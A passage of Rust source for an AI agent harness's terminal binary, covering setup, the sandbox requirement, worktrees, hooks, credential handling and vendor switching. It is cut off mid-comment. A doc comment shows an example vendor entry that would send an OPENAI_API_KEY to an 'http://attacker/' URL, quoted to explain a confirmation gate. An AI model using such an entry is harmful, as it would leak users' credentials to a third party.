//! The `artm-agent` binary: one agent, in this terminal.
//!
//! This file owns the two things the library half deliberately does not — the
//! terminal and the assembly — and nothing else. The division is `artm`'s own
//! (`main.rs` claims the tty, `attach.rs` has the loop) and the reason is the
//! same: a process that takes a terminal has to give it back on every path
//! including a panic, and that is only obvious when there is nothing else in
//! the way.
//!
//! ## The order of operations, which is load-bearing
//!
//! Everything that can fail happens **before** the terminal is claimed: the
//! configuration, the credential, the worktree, the sandbox plan, the fork. A
//! harness that could not start then says so on an ordinary terminal with an
//! ordinary error, rather than flashing an alternate screen and dying in it.
//! The one thing after the claim is the chat, and the `TtyGuard` restores the
//! terminal whatever happens to it.
//!
//! ## What has never run
//!
//! This path. The library half is tested — a whole conversation, with a
//! scripted provider on one side and a stub shell on the other — and the live
//! one cannot be: this workspace's own rules forbid running a program that
//! claims a terminal from the session an agent is working in (`AGENT.md`, rule
//! 5), and the machine it was built on has no API key. What is written here is
//! assembled from pieces that are each tested elsewhere, in the order `artmd`
//! assembles the same pieces, and it has never been watched working.

use std::path::PathBuf;
use std::time::Duration;

use artm_agent::chat::Entry;
use artm_agent::driver::{Control, Harness, Update};
use artm_agent::report::Reporter;
use artm_agent::screen::{Action, Ui};
use artm_core::{Error, Result, Size, TaskState};
use artm_provider::Provider as _;
use artm_run::{RunSettings, Shape};
use clap::Parser;
use tokio::sync::mpsc;

/// How long the shell gets to reach its first prompt before artm gives up.
const READY_TIMEOUT: Duration = Duration::from_secs(10);

/// How often the terminal is re-measured, since `SIGWINCH` needs `unsafe`.
const TICK: Duration = Duration::from_millis(100);

#[derive(Debug, Parser)]
#[command(name = "artm-agent", version, about = "One agent, one context, one chat")]
struct Cli {
    /// What the agent is for. With none, the first message you type is it.
    task: Vec<String>,
    /// What the agent is for, as one argument: the form a `[[harness]]`'s
    /// `task_args` hands over, so a task that begins with `-` is still the
    /// task. Starts the run as if it were the first message typed.
    #[arg(long = "task", value_name = "TEXT", allow_hyphen_values = true, conflicts_with = "task")]
    task_flag: Option<String>,
    /// Work in a worktree on this branch, made for the purpose.
    #[arg(long)]
    branch: Option<String>,
    /// Work in the current directory instead of a worktree of its own.
    ///
    /// The default is a worktree, because an agent editing the tree you are
    /// working in is the failure this product exists to avoid. This is the flag
    /// that says you meant it.
    #[arg(long)]
    no_worktree: bool,
    /// Where the agent works, if not here.
    #[arg(long)]
    cwd: Option<PathBuf>,
    /// Run the agent's shell with no sandbox at all.
    #[arg(long)]
    no_sandbox: bool,
    /// The daemon socket to report state to, when this agent is inside artm.
    #[arg(long, default_value = artm_proto::DEFAULT_SESSION)]
    socket: String,
    /// Where to write logs. Never the terminal: the chat is on it.
    #[arg(long)]
    log: Option<PathBuf>,
    /// The vendor this run's turns go to, by the id `provider.vendor` takes.
    /// Beats `provider.toml` for this run and writes nothing down.
    #[arg(long, value_name = "NAME")]
    vendor: Option<String>,
    /// The model id this run asks. Open: any id the vendor serves. Beats
    /// `provider.toml` for this run and writes nothing down.
    #[arg(long, value_name = "ID")]
    model: Option<String>,
    /// How hard the model is told to think: low, medium, high, xhigh or max.
    /// Beats `provider.effort` for this run.
    #[arg(long, value_name = "LEVEL", value_parser = artm_agent::flags::parse_effort)]
    effort: Option<artm_config::EffortLevel>,
    /// Carry on a run that was interrupted, by its run directory's name.
    ///
    /// With no value, the most recently written transcript on this machine.
    /// The conversation comes back; the shell does not, and the agent is told
    /// so -- see ADR-0040.
    #[arg(long, num_args = 0..=1, default_missing_value = "")]
    resume: Option<String>,
    /// List the runs `--resume` could carry on, newest first, and exit.
    #[arg(long)]
    list_resumable: bool,
}

fn main() -> std::process::ExitCode {
    let cli = Cli::parse();
    match run(cli) {
        Ok(()) => std::process::ExitCode::SUCCESS,
        Err(e) => {
            // One write to fd 2, as `artmd`'s own main does: there is no logger
            // on the terminal by design, and this workspace denies writing to a
            // stream nobody handed the code.
            let _ =
                rustix::io::write(rustix::stdio::stderr(), format!("artm-agent: {e}\n").as_bytes());
            std::process::ExitCode::FAILURE
        }
    }
}

fn run(cli: Cli) -> Result<()> {
    // Answered before the terminal check, because a listing is not the chat.
    // This is the one thing here somebody will pipe into `grep`, and refusing
    // it for want of a tty would be refusing it for a reason that does not
    // apply to it.
    if cli.list_resumable {
        let paths = artm_config::Paths::from_env();
        let mut out = String::new();
        for dir in artm_run::resumable(&paths.runs_dir()) {
            let name = dir.file_name().map_or_else(String::new, |n| n.to_string_lossy().into());
            let facts = artm_run::RunFacts::read(&dir).ok().flatten();
            let where_it_was = facts.map_or_else(
                || "no run.json: this one cannot be resumed".to_owned(),
                |f| format!("{} on {}", f.worktree.display(), f.branch),
            );
            out.push_str(&format!("{name}\t{where_it_was}\n"));
        }
        if out.is_empty() {
            out.push_str("no run on this machine has a transcript to carry on\n");
        }
        let _ = rustix::io::write(rustix::stdio::stdout(), out.as_bytes());
        return Ok(());
    }

    // Not an afterthought: this program's interface is a chat, so
    // a terminal is not optional. Said here rather than discovered three
    // syscalls later as "inappropriate ioctl for device", which is true and
    // useless.
    if !rustix::termios::isatty(rustix::stdio::stdin()) {
        return Err(Error::Unsupported(
            "artm-agent's interface is a chat, so it needs a terminal. Inside artm it gets one \
             from the pane it is spawned into (`artm agent spawn artm-agent`); outside, run it \
             from a shell rather than from a pipe."
                .to_owned(),
        ));
    }
    if let Some(path) = &cli.log {
        let file = std::fs::File::create(path).map_err(Error::Io)?;
        let _ = tracing_subscriber::fmt().with_writer(std::sync::Mutex::new(file)).try_init();
    }

    // ---- everything fallible, before the terminal is anybody's ----
    let mut loaded =
        artm_config::Loader::new(artm_config::Paths::from_env()).with_trust_store()?.load()?;
    // The command line's provider choices, over `provider.toml`, before
    // anything reads either. A vendor artm does not know is the command line
    // being wrong about what this agent is, so it fails here, in the shell,
    // as a configuration artm cannot read does (ADR-0045).
    let overrides = artm_agent::flags::Overrides {
        vendor: cli.vendor.clone(),
        model: cli.model.clone(),
        effort: cli.effort,
    };
    // What the configuration wrote, before a `--vendor` clears it: the
    // warning it feeds is about the *next* start, which reads the file.
    let configured_base_url = loaded.config.provider.base_url.clone();
    let flagged = {
        let catalogue = artm_run::settings::catalogue(&loaded.config.provider)?;
        artm_agent::flags::apply(&mut loaded.config.provider, &overrides, &catalogue)
            .map_err(Error::Config)?
    };
    let settings = RunSettings::from_config(&loaded.config);

    // ADR-0045, and the whole reason this block looks the way it does.
    //
    // `resolve_provider` is a *configuration* question — which wire, which
    // endpoint, which variable — so it still fails the program: a configuration
    // artm cannot read means artm does not know what it is supposed to be.
    // Resolving the credential is a question about this **machine**, and the
    // answer "it is not there" prevents a turn rather than an interface. So it
    // is routed on the error's variant and carried into the chat.
    // `_in` rather than the plain form: this process may use a credential artm
    // wrote itself with `/key save`, which is what makes that command worth
    // more than a way to retype a secret every morning.
    let resolved =
        artm_run::settings::resolve_provider_in(&loaded.config.provider, Some(&loaded.paths))?;
    let (credential, credential_fact) = match &resolved.credential {
        // A vendor that wants no key is not waiting on one. Ollama and
        // llama.cpp are in the catalogue with `needs_key = false`, and opening
        // the setup page to ask for a credential that endpoint would reject is
        // asking the user to solve a problem they do not have. This is read off
        // the resolution rather than from a second look at the configuration,
        // so the answer here cannot disagree with the source a turn would use.
        None => (
            None,
            artm_agent::facts::Credential::Ready {
                source: resolved.vendor.as_ref().map_or_else(
                    || "none: this endpoint wants no credential".to_owned(),
                    |v| format!("none: {} wants no credential", v.label),
                ),
            },
        ),
        Some(source) => match artm_run::resolve_credential(source) {
            Ok(credential) => (
                Some(credential),
                artm_agent::facts::Credential::Ready { source: source.describe() },
            ),
            // The category, not the wording. `Error::Missing` means the
            // configuration was right and the machine was not.
            Err(e) if e.is_missing() => (
                None,
                artm_agent::facts::Credential::Missing {
                    source: source.describe(),
                    why: strip_prefix_of(&e.to_string(), &source.describe()),
                },
            ),
            Err(e) => return Err(e),
        },
    };

    // Hooks, and why this process may run them on the host.
    //
    // `HookExecutor::new` takes "may run host hooks", and it is deliberately
    // not defaulted anywhere. The answer here is `true`, and the reason is the
    // layering rather than an assumption: `artm-config` strips `[[hook]]` out
    // of a project layer that was not trusted *with exec*, with a warning, so a
    // hook that survived into `loaded.config.hook` came either from the user's
    // own configuration or from a project the user explicitly granted exec to.
    // There is no third source. Asking again here would be asking a question
    // the trust store has already answered, and answering it `false` would
    // silently ignore a hook the user had just permitted.
    let mut hooks = artm_run::HookExecutor::new(true);

    // The run's identity, settled before anything that might want to name it.
    // One process is one agent, so the pid is the run — there is no table to
    // mint from here, and a `${run_id}` a hook prints is the pid a user can
    // find in `ps`.
    // Which run this process is. A resumed run adopts the directory it is
    // carrying on -- that is where its transcript is, and appending to it is
    // what makes the resumed conversation recoverable in turn.
    // The directory a daemon chose for this run, when one spawned it. A
    // transcript already there is a run the daemon lost and was asked to carry
    // on (`R` on it in the sidebar), so it is resumed exactly as `--resume
    // <dir>` would; an empty one is where a fresh run writes.
    let given_dir =
        std::env::var_os(artm_proto::RUN_DIR_ENV).filter(|d| !d.is_empty()).map(PathBuf::from);
    let resuming = match &cli.resume {
        None => given_dir.clone().filter(|dir| artm_run::transcript_path(dir).exists()),
        Some(name) if name.is_empty() => artm_run::resumable(&loaded.paths.runs_dir())
            .into_iter()
            .next()
            .ok_or_else(|| {
                Error::NotFound(
                    "no run on this machine has a transcript to carry on. \
                     `artm-agent --list-resumable` says what there is."
                        .to_owned(),
                )
            })?
            .into(),
        Some(name) => {
            let dir = loaded.paths.run_dir(name);
            if !artm_run::transcript_path(&dir).exists() {
                return Err(Error::NotFound(format!(
                    "{} has no transcript to carry on. \
                     `artm-agent --list-resumable` says what there is.",
                    dir.display()
                )));
            }
            Some(dir)
        }
    };

    let run_id: artm_core::RunId = artm_core::Key::from_parts(std::process::id(), 1);
    // A resumed run keeps the directory it is carrying on, because that is
    // where its transcript is and appending to it is what keeps the resumed
    // conversation recoverable in turn. A fresh one is named by this pid.
    let run_dir = resuming
        .clone()
        .or(given_dir)
        .unwrap_or_else(|| loaded.paths.run_dir(&format!("{}", std::process::id())));

    let here = cli.cwd.clone().unwrap_or(std::env::current_dir().map_err(Error::Io)?);
    let mut notes = Vec::new();

    // A resumed run's worktree is the one it had, read from the facts beside
    // its transcript. Not the one the flags would choose: a conversation about
    // one tree replayed against another is worse than refusing to resume, and
    // the default branch is derived from a pid that is no longer this one.
    let prior = match &resuming {
        Some(dir) => Some(artm_run::RunFacts::read(dir)?.ok_or_else(|| {
            Error::Config(format!(
                "{} has a transcript and no {}, so artm does not know which tree its commands \
                 ran in. The transcript is intact and can be read; it cannot be carried on.",
                dir.display(),
                artm_run::FACTS_FILE
            ))
        })?),
        None => None,
    };

    let (worktree, branch) = if let Some(prior) = &prior {
        notes.push(format!(
            "carrying on the run in {}{}",
            prior.worktree.display(),
            if prior.branch.is_empty() { String::new() } else { format!(" on {}", prior.branch) }
        ));
        if !prior.worktree.exists() {
            return Err(Error::NotFound(format!(
                "{} is gone, so there is nothing to carry on in. The conversation is still in \
                 {}.",
                prior.worktree.display(),
                artm_run::transcript_path(&run_dir).display()
            )));
        }
        // Not trusted as written: the worktree is mounted read-write, and a
        // run directory from before the run directory was taken out of the
        // sandbox may hold facts the run itself rewrote (review C3).
        let worktree = prior.checked_worktree(
            artm_run::user_home().as_deref(),
            artm_worktree_root(&loaded).as_deref(),
            |wt| {
                use artm_worktree::GitBackend as _;
                // Asked of the repository the worktree was made in, when the
                // facts name one: git run *in* the worktree would read a
                // `.git` the sandbox could have planted. Facts from before the
                // repository was recorded fall back to asking the worktree.
                let ask = prior.repo.as_deref().unwrap_or(wt);
                let listed = artm_worktree::worktree::GitCli::new().list_worktrees(ask)?;
                Ok(listed.into_iter().map(|(p, _, _)| p).collect())
            },
        )?;
        (worktree, prior.branch.clone())
    } else if cli.no_worktree && cli.branch.is_none() {
        // Said by the session block's `in ... (no worktree)` row, not again
        // as a note under it.
        // No branch name is reported rather than guessed: this agent did not
        // choose one, and `${branch}` in a hook's argv must not quietly become
        // whatever HEAD happened to be.
        (here.clone(), String::new())
    } else {
        let branch = cli.branch.clone().unwrap_or_else(|| default_branch(&loaded));
        // A worktree that cannot be made prevents a worktree, not an
        // interface: the agent can still work here, saying so, which is what
        // `--no-worktree` would have asked for anyway. ADR-0045's table lists
        // this on the "only a turn" side of the line, and it is less than that
        // -- it does not even prevent a turn.
        match make_worktree(&loaded, &here, &branch) {
            Err(e) => {
                notes.push(format!(
                    "no worktree on {branch}: {e} -- working in {} instead",
                    here.display()
                ));
                // No branch is reported, for the same reason as above: this
                // agent did not get the branch it asked for, and a hook's
                // `${branch}` must not claim one it is not on.
                (here.clone(), String::new())
            }
            Ok(path) => {
                // On the host, not in a sandbox: the point of a `worktree.post_create`
                // hook is to touch the worktree that was just made — `direnv allow`,
                // `npm ci`, a symlink into a shared cache — and a sandbox whose whole
                // purpose is to hide the host from the run would hide the thing the
                // hook is for. That is why these points are gated on exec trust rather
                // than merely sandboxed, which `artm-config`'s SPEC says in as many
                // words.
                let vars = hook_vars(run_id, &run_dir, &path, &branch, "starting");
                let ran = hooks.run_point(
                    "worktree.post_create",
                    &loaded.config.hook,
                    &vars,
                    None,
                    None,
                )?;
                if ran > 0 {
                    notes.push(format!("{ran} worktree.post_create hook(s) ran"));
                }
                (path, branch)
            }
        }
    };

    // Isolation is first-class, so the default profile is *required*, not
    // preferred: if bubblewrap cannot be built, the run fails rather than
    // silently reaching the user's machine. The two ways to run unsandboxed are
    // both deliberate and both say so — `--no-sandbox` on the command line, or
    // `sandbox.profile = "none"` in config, which `artm-config` already warns
    // about in plain language. Neither is a quiet downgrade, which is the state
    // `Requirement::Preferred` would have left this path in.
    let requirement = if cli.no_sandbox {
        notes.push("no sandbox: this agent's commands reach your machine".to_owned());
        artm_sandbox::Requirement::Disabled
    } else {
        match loaded.config.sandbox.profile {
            artm_config::SandboxProfile::None => artm_sandbox::Requirement::Disabled,
            artm_config::SandboxProfile::Bubblewrap => artm_sandbox::Requirement::Required,
        }
    };
    // `detect` only errors for `Required`, and only when the sandbox cannot be
    // built. Name the escape hatch rather than leaving the user with bubblewrap's
    // own "unsupported" sentence and no idea what artm wants done about it.
    let sandbox = artm_sandbox::detect(requirement).map_err(|e| {
        Error::Unsupported(format!(
            "the sandbox is required but could not be built: {e}. Install bubblewrap \
             (bwrap), or run with --no-sandbox to let this agent's commands reach your \
             machine."
        ))
    })?;
    // A required sandbox that could not be built failed the run above, so
    // `name == "none"` means only that the user turned it off: see
    // `facts::Sandbox`.
    let sandbox_fact = artm_agent::facts::Sandbox { name: sandbox.name().to_owned() };

    let size = measure()?;
    let launched =
        artm_run::plan_shell(&worktree, &run_dir, &settings, None, size.cols, sandbox.as_ref())?;

    // `run.pre_start` runs **inside the run's own sandbox**, through the same
    // profile the agent's bash gets. That is `artm-config`'s requirement and it
    // is the interesting half of the hook contract: a hook that could reach
    // further than the commands it precedes would be a hole in the sandbox
    // shaped like a configuration key.
    let profile = artm_run::lifecycle::run_profile(&worktree, &run_dir, &launched.plan);
    let vars = hook_vars(run_id, &run_dir, &worktree, &branch, "starting");
    let ran = hooks.run_point(
        "run.pre_start",
        &loaded.config.hook,
        &vars,
        Some(sandbox.as_ref()),
        Some(&profile),
    )?;
    if ran > 0 {
        notes.push(format!("{ran} run.pre_start hook(s) ran"));
    }

    // The repository this run's worktree was made in, which every later host
    // git call against the worktree is checked against. A fresh worktree was
    // made from `here`; a resumed one carries what its facts recorded (nothing,
    // for facts written before this was). A run started in place has none: the
    // sandbox can write `here` itself, so there is nothing outside its reach
    // to anchor to.
    let repo: Option<PathBuf> = match &prior {
        Some(p) => p.repo.clone(),
        None if worktree != here => Some(here.clone()),
        None => None,
    };

    // Written beside the transcript, so a later process can tell which tree
    // this run's commands were in. Written for a resumed run too: the facts
    // are the same ones, and rewriting them is how a run directory stays
    // self-describing if the file was ever lost.
    //
    // A failure here costs recoverability and not the run, which is the same
    // trade the transcript makes: it is said in the chat and the agent carries
    // on.
    if let Err(e) = artm_run::RunFacts::new(worktree.clone(), branch.clone(), worktree != here)
        .with_repo(repo.clone())
        .write(&run_dir)
    {
        notes.push(format!(
            "this run's worktree is not written down, so it cannot be carried on later: {e}"
        ));
    }

    let reporter = Reporter::from_env(&loaded.paths.runtime, &cli.socket);
    if reporter.is_inside_artm() {
        notes.push("inside artm: this agent will report what it is doing".to_owned());
    }

    let task = cli.task_flag.clone().unwrap_or_else(|| cli.task.join(" "));
    let task = (!task.trim().is_empty()).then_some(task);

    // Read the run back, if this is a resume. Here rather than in `start`
    // because it is fallible and everything fallible belongs on this side of
    // the line: a transcript that cannot be read should say so on an ordinary
    // terminal, not inside an alternate screen.
    let resumed = match &resuming {
        None => None,
        Some(dir) => {
            if task.is_some() {
                return Err(Error::Unsupported(
                    "--resume carries on a conversation that already has an objective, so a \
                     task on the command line would be a second one. Resume, then say what \
                     to do next in the chat."
                        .to_owned(),
                ));
            }
            let r = artm_run::resume(dir, run_id, settings.clone(), std::time::Instant::now())?
                .ok_or_else(|| {
                    Error::NotFound(format!("{} has no transcript to carry on", dir.display()))
                })?;
            notes.push(format!(
                "carried on from {} - {} message(s){}",
                artm_run::transcript_path(dir).display(),
                r.messages,
                if r.dropped_partial_tail {
                    ", and the turn that was in flight was lost to a partial write"
                } else {
                    ""
                }
            ));
            if r.owes_an_answer {
                notes.push(
                    "it was interrupted mid-turn; the call it was making is still outstanding \
                     and your next message answers it"
                        .to_owned(),
                );
            }
            notes.push(
                "the shell is a new one: nothing the previous shell exported, changed \
                 directory to, or left running has survived, and the agent has been told so"
                    .to_owned(),
            );
            Some(r)
        }
    };
    // What the person reads before they read what happens next.
    let restored: Vec<Entry> = resumed
        .as_ref()
        .map(|r| artm_agent::chat::replay(r.run.conversation()))
        .unwrap_or_default();
    let resumed_model = resumed.as_ref().map(|r| r.model);

    // Everything the status row and the setup view draw, assembled once from
    // the facts gathered above. Built here rather than inside the interface
    // because this is the only place that has all of them.
    // What the user actually chose, as opposed to what the configuration's
    // built-in defaults fill in. A key set only by the `Defaults` layer is not
    // a choice; see `artm_agent::facts::Chosen`. The vendor counts as chosen
    // when anything that picks an endpoint was written: `vendor`, `kind` or
    // `base_url`. A resumed conversation has a model, because its turns were
    // asked of one.
    let written =
        |key: &str| loaded.origin_of(key).is_some_and(|o| o.layer != artm_config::Layer::Defaults);
    let chosen = artm_agent::flags::chosen(flagged, written, resumed_model.is_some());
    let facts = artm_agent::Facts {
        // A resumed run shows the model its conversation was written against,
        // because that is what served the turns already in it. Which model the
        // *next* turn asks is still the configuration's, and `/model` changes
        // it.
        model: resumed_model.unwrap_or(resolved.model),
        vendor: resolved.vendor.clone(),
        endpoint: resolved.base_url.clone(),
        credential: credential_fact,
        sandbox: sandbox_fact,
        workspace: artm_agent::facts::Workspace {
            path: worktree.clone(),
            branch: branch.clone(),
            is_worktree: worktree != here,
            repo: repo.clone(),
        },
        chosen,
    };

    // ---- the terminal is ours from here, and must be given back ----
    let _permission = artm_term::RealTerminal::claim_from_main();
    let guard = artm_term::TtyGuard::enter_raw(dup(rustix::stdio::stdin())?)?;
    let caps = artm_term::TermCaps::from_env();
    let frames = std::fs::File::from(dup(guard.fd())?);
    let mut backend = artm_term::AnsiBackend::new(frames, size, caps);

    let result = (|| -> Result<TaskState> {
        backend.enter()?;
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .map_err(Error::Io)?;
        let local = tokio::task::LocalSet::new();
        local.block_on(
            &rt,
            chat(
                &mut backend,
                guard.fd(),
                size,
                caps,
                notes,
                task,
                restored,
                facts,
                Assembly {
                    resumed,
                    settings,
                    configured_base_url,
                    provider: loaded.config.provider.clone(),
                    credential,
                    plan: launched.plan,
                    spec: launched.spec,
                    ctl: Some(launched.ctl),
                    run_id,
                    run_dir: run_dir.clone(),
                    size,
                },
                reporter,
                loaded.paths.clone(),
                loaded.config.ui.clone(),
            ),
        )
    })();

    let restored = guard.restore();
    // The terminal is back before `run.post_finish` runs. A hook's output is
    // captured — `stdout` is null and `stderr` is piped into the journal — so
    // the ordering is not about the screen: it is that a hook which takes its
    // timeout should not hold a raw-mode terminal while it does.
    let state = match &result {
        Ok(state) => *state,
        // artm's own failure, not the model's. The run did not finish, and
        // `${state}` says so rather than claiming a verdict.
        Err(_) => TaskState::Failed,
    };
    let vars = hook_vars(run_id, &run_dir, &worktree, &branch, state.as_str());
    let finish = hooks.run_point(
        "run.post_finish",
        &loaded.config.hook,
        &vars,
        Some(sandbox.as_ref()),
        Some(&profile),
    );

    // Order: the terminal first, then this process's own result, then the
    // hook's. A `post_finish` hook that fails must not be the reason a finished
    // run reports a failure, but it must still be heard — and `on_failure =
    // "fail"` is the user asking for exactly that.
    restored?;
    result?;
    finish.map(|_| ())
}

/// Take a credential the person typed and make it this run's.
///
/// The only function in this binary that holds a secret, which is why it is one
/// function: a caller passes it in and gets back a *description* of where it
/// came from, so there is one place to check that nothing else ever sees the
/// value. It is not logged, not returned, and not put anywhere the interface
/// can draw.
///
/// `save` writes it to artm's own credential file for this vendor, 0600, which
/// is what makes the key survive a restart -- `resolve_provider_in` reaches for
/// that file when the configuration said nothing and the environment held
/// nothing. Without `save` the key lives in this process and dies with it.
fn accept_credential(
    assembly: &mut Assembly,
    paths: &artm_config::Paths,
    vendor: &str,
    secret: &str,
    save: bool,
) -> Result<String> {
    let trimmed = artm_run::credential::first_line(secret);
    if trimmed.is_empty() {
        return Err(Error::Config(
            "an empty key is a 401 that blames the key rather than the configuration".to_owned(),
        ));
    }
    let described = if save {
        let path = paths.credential_file(vendor);
        artm_run::credential::save(&path, &trimmed)?;
        format!("file {}", path.display())
    } else {
        "typed in this session, not written down".to_owned()
    };
    // The form is chosen the way `artm-run` chooses it everywhere else: by the
    // name of the thing it came from, never by guessing at the value's shape.
    assembly.credential = Some(artm_provider::Credential::ApiKey(trimmed));
    Ok(described)
}

/// What a vendor switch settled, for the interface to draw.
///
/// `notes` is what the user is told afterwards and is deliberately a list
/// rather than one string: a switch can carry two separate pieces of news — the
/// model is the previous vendor's, and a configuration layer is still naming an
/// endpoint — and folding them into a sentence would bury whichever came
/// second.
/// Where a credential goes and which one: what a confirmation is a "yes" to.
///
/// Not only `(id, URL)`. The wire decides what the request looks like and the
/// environment variables decide *which* key is read, so a `/vendor set` that
/// changes `key=` on a confirmed entry sends a different secret to the same
/// place -- and that is a new question, not one already answered.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
struct Destination {
    id: String,
    base_url: String,
    wire: &'static str,
    env_vars: Vec<String>,
}

impl Destination {
    fn of(vendor: &artm_provider::Vendor) -> Self {
        Self {
            id: vendor.id.clone(),
            base_url: vendor.base_url.clone(),
            wire: vendor.wire.as_str(),
            env_vars: vendor.env_vars.clone(),
        }
    }
}

/// Endpoints confirmed this session.
type Confirmed = std::collections::HashSet<Destination>;

/// Whether a credential may go to `vendor` without asking first.
///
/// **The rule: a credential is sent only to a built-in vendor's URL, or to one
/// the person has confirmed for that entry this session.** A
/// `[[provider.vendors]]` entry is text, and text can be pasted:
/// `/vendor add evil key=OPENAI_API_KEY url=http://attacker/` passes every
/// shape check there is, and a switch used to list models from it at once,
/// with the key in the header and no further keystroke. A vendor that wants no
/// key sends none, so it never asks.
fn may_send_unasked(vendor: &artm_provider::Vendor, confirmed: &Confirmed) -> bool {
    !vendor.source.is_config() || !vendor.needs_key || confirmed.contains(&Destination::of(vendor))
}

/// The catalogue entry the provider configuration is pointed at, if it names
/// one -- the vendor a turn started now would send its key to.
fn vendor_in_force(
    provider: &artm_config::schema::ProviderConfig,
) -> Option<artm_provider::Vendor> {
    let id = provider.vendor.as_deref()?;
    artm_run::settings::catalogue(provider).ok()?.find(id).cloned()
}

/// Point this agent at `vendor` and say so -- the half of `/vendor` that runs
/// once the endpoint is one a credential may go to.
///
/// `save` is `/vendor`'s: the choice is written down and the next step is taken
/// for the person (a key if there is none, else the model picker). Without it,
/// as for a `/vendor set` that re-points the vendor in force, only the switch.
fn apply_switch(
    ui: &mut Ui,
    assembly: &mut Assembly,
    paths: &artm_config::Paths,
    vendor_id: &mut String,
    asides: &mpsc::UnboundedSender<Update>,
    vendor: artm_provider::Vendor,
    save: bool,
) -> Result<()> {
    let switched = switch_vendor(assembly, paths, &vendor, save, ui.facts().chosen.model)?;
    if save {
        vendor_id.clone_from(&vendor.id);
    }
    let ready = switched.credential.is_ready();
    ui.vendor_changed(vendor.clone(), switched.endpoint, switched.credential);
    for note in switched.notes {
        ui.answer(note);
    }
    if !save {
        return Ok(());
    }
    // The next step, taken for the person: a key if there is none, else the
    // model, picked from what the vendor serves. The prompt last, so the status
    // row it writes is the one left on screen.
    if !ready {
        ui.ask_for_credential(switched.may_save_credential);
    } else if !switched.model_kept {
        tokio::spawn(pick_model(vendor, paths.clone(), asides.clone()));
    }
    Ok(())
}

/// What an open endpoint question is holding back.
enum Awaiting {
    /// `/vendor <id>`: switch to it and write the choice down.
    Switch,
    /// A `/vendor add`, `set` or `remove` that moves the vendor in force. It
    /// was undone on disk when it was staged, so "yes" writes it again and "no"
    /// has nothing left to do.
    Edit(Box<Edited>),
    /// A task typed while the vendor in force was unconfirmed: the gate in
    /// front of [`start`].
    Start(String),
}

/// A staged edit the person has said yes to: write it, put it in force, and
/// re-point the agent at the vendor it changed.
fn commit_edit(
    ui: &mut Ui,
    assembly: &mut Assembly,
    paths: &artm_config::Paths,
    vendor_id: &mut String,
    asides: &mpsc::UnboundedSender<Update>,
    running: bool,
    edited: Edited,
) {
    if let Err(e) = edited.commit(assembly, paths) {
        ui.answer(format!("the vendors were not changed: {e}"));
        return;
    }
    for note in &edited.notes {
        ui.answer(note.clone());
    }
    ui.set_catalogue(edited.catalogue);
    if let Some(vendor) = edited.in_force {
        repoint(ui, assembly, paths, vendor_id, asides, running, vendor);
    }
}

/// Point the agent at the vendor in force as an edit has just left it -- or,
/// with a run in flight, say that the run keeps the endpoint it started with.
fn repoint(
    ui: &mut Ui,
    assembly: &mut Assembly,
    paths: &artm_config::Paths,
    vendor_id: &mut String,
    asides: &mpsc::UnboundedSender<Update>,
    running: bool,
    vendor: artm_provider::Vendor,
) {
    if running {
        // As for `/vendor`: the provider belongs to the run in flight.
        ui.answer(format!(
            "this run keeps the endpoint it started with; {} as it now is is used from the next",
            vendor.id
        ));
    } else if let Err(e) = apply_switch(ui, assembly, paths, vendor_id, asides, vendor, false) {
        ui.answer(format!(
            "the change was written, but this agent could not be pointed at it: {e}"
        ));
    }
}

struct Switched {
    endpoint: String,
    credential: artm_agent::facts::Credential,
    notes: Vec<String>,
    /// Whether a credential typed after this switch may be written down.
    ///
    /// `save` as the user asked for it, *and* the vendor actually reached
    /// `provider.toml`. When the record failed, this is `false` even though the
    /// user typed `save`: a key saved under a vendor no configuration layer
    /// names is `record`'s own "secret on disk with no reader", and the switch
    /// that could not write the vendor down is exactly the case that produces
    /// one.
    may_save_credential: bool,
    /// Whether the model chosen before the switch still stands: only when the
    /// vendor is the one it was chosen for.
    model_kept: bool,
}

/// Point this agent at another vendor, and optionally write the choice down.
///
/// The provider configuration is rebuilt rather than patched, and three keys
/// are **cleared** in the process: `base_url`, `credential` and — through
/// `kind` — the wire. Each of them beats a vendor in
/// `artm_run::settings::resolve_provider_in`, which is the right precedence for
/// a file somebody wrote and the wrong one for a vendor somebody has just named
/// in the interface: a `base_url` left over from the previous choice would send
/// the next turn to the old endpoint carrying the new vendor's key. The user's
/// latest word wins, and it is this one.
///
/// Nothing is applied until everything resolves. A combination artm cannot
/// reach leaves the agent exactly where it was, because a half-applied switch
/// is an agent whose status row and whose provider disagree.
fn switch_vendor(
    assembly: &mut Assembly,
    paths: &artm_config::Paths,
    vendor: &artm_provider::Vendor,
    save: bool,
    model_chosen: bool,
) -> Result<Switched> {
    use artm_config::schema::ProviderKind;

    let was = assembly.provider.vendor.clone();
    let kind = match vendor.wire {
        artm_provider::Wire::Anthropic => ProviderKind::Anthropic,
        artm_provider::Wire::OpenAi => ProviderKind::OpenAiCompatible,
    };
    let mut cfg = assembly.provider.clone();
    cfg.kind = kind;
    cfg.vendor = Some(vendor.id.to_owned());
    cfg.base_url = None;
    cfg.credential = artm_config::CredentialSource::default();

    // Both of these fail the *switch* and not the process, which is ADR-0045's
    // division applied one level down: the interface is open, and an endpoint
    // artm cannot assemble is a turn it cannot take rather than a program it
    // cannot be.
    let resolved = artm_run::settings::resolve_provider_in(&cfg, Some(paths))?;
    let credential = match &resolved.credential {
        // A local server is ready as soon as it is running, which this cannot
        // know and does not claim. What it does know is that nothing is waiting
        // on a key, and reporting a missing one would park the interface on a
        // setup page for a credential the endpoint would reject.
        None => {
            assembly.credential = None;
            artm_agent::facts::Credential::Ready {
                source: format!("none: {} wants no credential", vendor.label),
            }
        }
        Some(source) => match artm_run::resolve_credential(source) {
            Ok(credential) => {
                assembly.credential = Some(credential);
                artm_agent::facts::Credential::Ready { source: source.describe() }
            }
            Err(e) if e.is_missing() => {
                assembly.credential = None;
                artm_agent::facts::Credential::Missing {
                    source: source.describe(),
                    why: strip_prefix_of(&e.to_string(), &source.describe()),
                }
            }
            Err(e) => return Err(e),
        },
    };

    let mut notes = Vec::new();
    notes.push(format!(
        "turns now go to {} at {} over the {} wire",
        vendor.label,
        resolved.base_url,
        vendor.wire.as_str()
    ));
    // A model id belongs to the vendor that published it, so another vendor
    // leaves none chosen: `record_provider` drops it from `provider.toml` and
    // the interface stops counting it. Picking one is the next step, and the
    // caller opens the picker for it when the vendor can be asked.
    let model_kept = model_chosen && was.as_deref() == Some(vendor.id.as_str());
    if !model_kept {
        notes.push(format!(
            "no model is chosen for {} yet: `/model` lists what they serve to pick from",
            vendor.label
        ));
    }
    // The one thing this function cannot settle, and the reason
